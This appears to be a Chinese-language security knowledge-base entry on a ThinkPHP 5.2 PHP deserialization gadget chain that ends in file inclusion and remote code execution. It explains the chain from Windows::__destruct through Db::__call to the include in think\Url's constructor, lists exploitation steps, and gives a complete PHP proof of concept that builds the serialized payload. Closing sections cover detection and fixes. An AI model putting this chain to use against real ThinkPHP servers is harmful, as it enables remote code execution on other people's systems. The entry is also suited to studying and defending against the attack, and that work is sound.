---
id: web-php-deserialization-thinkphp52-db-call-url-runtimepath-route-include-rce
title: ThinkPHP 5.2 反序列化链：toArray append→think\Db::__call 用 config['query'] 实例化 think\Url，构造器 include runtimePath/route.php 包含 getshell
type: scenario
domain: web
path: web/php/deserialization
technique: thinkphp52-db-call-url-runtimepath-route-include-rce
tags:
- php
- thinkphp
- thinkphp52
- deserialization
- pop-chain
- magic-method
- call
- url
- file-inclusion
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1252
  verified_at: '2026-12-14T13:55:24+08:00'
  notes: 已对照原文核对 5.2 方法三 PoC、Db::__call 与 Url::__construct 源码及 phpinfo 回显；原文明确利用条件为可上传/写入 route.php（PHP 7.2.1 环境），未明确标注受影响版本区间，未设置 affected_versions
url: /docs/web/php/deserialization/web-php-deserialization-thinkphp52-db-call-url-runtimepath-route-include-rce/
draft: false
kb_aliases:
- TP5.2 Db::__call 链
- ThinkPHP 5.2 反序列化链
- think\Url 构造器文件包含
- runtimePath route.php 包含
- Db config query 任意类实例化
---

## 一句话结论

ThinkPHP 5.2 移除了 5.1 链使用的 `Request::__call`，但 `think\Db::__call` 仍会按 `$this->config['query']` 把类名取出并 `new $class($this->connection)`：把 `query` 设为 `\think\Url`、`connection` 设为 runtimePath 可控的 `think\App`，`Url::__construct` 会 `include $app->getRuntimePath().'route.php'`，攻击者只需能把带 PHP 代码的 route.php 写到该路径（任意上传/写入点），反序列化触发后即文件包含 getshell。

## 原理

- **链头不变**：`think\process\pipes\Windows::__destruct()→removeFiles()` 对 `$this->files` 元素执行 `file_exists()`；元素为对象时触发其 `__toString`。用 `think\model\Pivot`（Model 子类，组合 `Conversion` trait）承接，`__toString→toJson→toArray`。
- **append 分支产生可控方法调用**：5.2 的 `Conversion::toArray()` 中 `if (!empty($this->append)) { foreach ($this->append as $key => $name) { if (is_array($name)) { $this->appendAttrToArray($item, $key, $name); } } }`；`appendAttrToArray` 里 `$relation = $this->getRelation($key)`（`relation` 中无该键返回空），随后 `$relation = $this->getAttr($key)`，其值取自可控 `data[$key]`；`if ($relation) { $relation->visible($name); }`——对 `$relation` 调用不存在的 `visible` 方法。
- **Db::__call 是任意类实例化点**：`think\Db::__call($method, $args)` 的实现为
  ```php
  $class = $this->config['query'];
  $query = new $class($this->connection);
  return call_user_func_array([$query, $method], $args);
  ```
  `config['query']` 与 `connection` 都是反序列化可控属性，等于“类名可控、构造参数可控”的任意类实例化原语，且实例化发生在 `call_user_func_array` 之前。
- **Url 构造器包含固定文件名**：`think\Url::__construct(App $app, array $config = [])` 中 `if (is_file($app->getRuntimePath() . 'route.php')) { $app->route->import(include $app->getRuntimePath() . 'route.php'); }`；`App::getRuntimePath()` 直接返回可控的 `$this->runtimePath`，因此 include 的目标路径由攻击者决定（原文用 phpstudy 的 WWW 路径）。
- **为什么能 getshell**：include 执行 route.php 内的 PHP 代码；只要攻击者有一个能把文件写到已知路径的入口（上传、日志写入、任意文件写等），就能让反序列化触发点包含并执行该文件。`$app->route` 需要是可被 `import` 调用的对象（原文用 `think\route\RuleName`）。
- **与 5.1 链的关系**：5.1 链一依赖 `Request::__call` 把调用导向 `isAjax→param→input→filterValue` 的 `call_user_func`；5.2 中该魔术方法已移除，本条用 `Db::__call` 的“按配置实例化类”特性把终点换成文件包含，属于 5.2 专属的替代后链。

## 触发条件

- 目标为 ThinkPHP 5.2（原文环境 PHP 7.2.1），存在可控 `unserialize()` 入口且未限制 `allowed_classes`。
- 攻击者能把内容可控的 `route.php` 写到 `App.runtimePath` 指向的目录（原文即网站可写路径，利用条件为任意文件上传/写入）。
- `think\process\pipes\Windows`、`think\model\Pivot`、`think\Db`、`think\Url`、`think\App`、`think\route\RuleName` 可被自动加载。

## 利用步骤

1. 确认目标为 TP5.2 且存在反序列化入口（原文在 `public/index.php` 加 `unserialize(base64_decode($_POST['code']))` 复现）。
2. 构造对象图：
   - `Windows.files=[Pivot]`；
   - `Pivot`（Model）：`append=['lin'=>[]]`（键与 data 同名）、`data=['lin'=>new think\Db()]`；
   - `think\Db`：`config=['query'=>'\think\Url']`、`connection=new think\App()`；
   - `think\App`：`runtimePath` 设为 route.php 所在目录（末尾带斜杠）、`route=new think\route\RuleName()`。
3. 把含 PHP 代码的 `route.php` 写到 `runtimePath` 目录（原文用 `D:/phpstudy/PHPTutorial/WWW/thinkphp/tp5.2/`）。
4. `urlencode(serialize($payload))` 提交到反序列化入口；`Windows::__destruct` 触发链后 `new \think\Url(new \think\App())` 执行 `include runtimePath.'route.php'`，代码执行。
5. 原文以 `var_dump($app->getRuntimePath().'route.php')` 与 `is_file()` 返回 true、以及被包含文件输出 phpinfo 验证链闭合。

## PoC

```php
<?php
namespace think;
class App{
    protected $runtimePath;
    public function __construct(string $rootPath = ''){
        $this->rootPath = $rootPath;
        $this->runtimePath = "D:/phpstudy/PHPTutorial/WWW/thinkphp/tp5.2/";
        $this->route = new \think\route\RuleName();
    }
}
class Db{
    protected $connection;
    protected $config;
    function __construct(){
        $this->config = ['query'=>'\think\Url'];
        $this->connection = new \think\App();
    }
}
abstract class Model{
    protected $append = [];
    private $data = [];
    function __construct(){
        $this->append = ["lin"=>[]];
        $this->data = ["lin"=>new \think\Db()];
    }
}
namespace think\route;
class RuleName{}
namespace think\model;
class Pivot extends \think\Model{}
namespace think\process\pipes;
class Windows{
    private $files = [];
    public function __construct(){
        $this->files = [new \think\model\Pivot()];
    }
}
namespace {
    echo urlencode(serialize(new \think\process\pipes\Windows()));
}
```

```text
反序列化 → Windows::__destruct → removeFiles → file_exists(Pivot) → Pivot::__toString
  → toJson → toArray → appendAttrToArray('lin') → getAttr('lin')=think\Db
  → Db->visible(...) → Db::__call → new \think\Url(new \think\App())
  → Url::__construct → is_file(runtimePath.'route.php') → include → RCE
```

## 变体与关联

- **与 5.1 链一对比**：5.1 的 `Request::__call→isAjax→param→input→filterValue` 链在 5.2 失效（Request 无 `__call`）；本链用 `Db::__call` 的任意类实例化替代，终点是文件包含而非 `call_user_func`。
- **与 5.2 withAttr 链对比**：同一 `Windows→Pivot→toArray` 前缀，withAttr 链直接以变量函数执行命令，不需要文件写前置；本链需要可控 `runtimePath` 与已落地的 route.php，但可在 `system` 被禁用或 withAttr 分支被裁剪时使用。
- **同族**：TP8 的 `DbManager::__call→createConnection` 也是“配置驱动任意类实例化”，但由 Memcached 构造器触发 `__toString`、终点为 withAttr RCE；本条是 TP5.2 `Db::__call` + `Url` 构造器 include。
- **修复**：`unserialize` 使用 `allowed_classes` 白名单；升级框架；`Url::__construct` 对 route.php 做完整性/路径校验；禁止 runtime 目录可写或可上传。

## 检测与防御

- 检测：序列化串中出现 `think\Db`、`config` 里 `query` 指向类名、`think\App` 的 `runtimePath` 属性、`think\Url`；关注 runtime 目录出现 `route.php` 的写入事件与随后 include 行为。
- 防御：反序列化入口白名单；`runtimePath` 固定为不可写目录；上传/写入点不得落到 runtime；升级 ThinkPHP 并审计自定义反序列化点。
